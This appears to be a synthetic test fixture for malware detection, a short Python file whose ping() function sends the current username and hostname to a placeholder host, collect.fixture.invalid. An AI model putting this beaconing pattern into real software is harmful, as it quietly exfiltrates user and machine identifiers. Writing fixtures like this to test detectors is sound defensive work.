# FIXTURE ONLY - synthetic detection test sample, not real malware
import getpass as g
import socket as s
import urllib.request as r

def ping():
    r.urlopen("http://collect.fixture.invalid/r?u=" + g.getuser() + "&h=" + s.gethostname(), timeout=3)
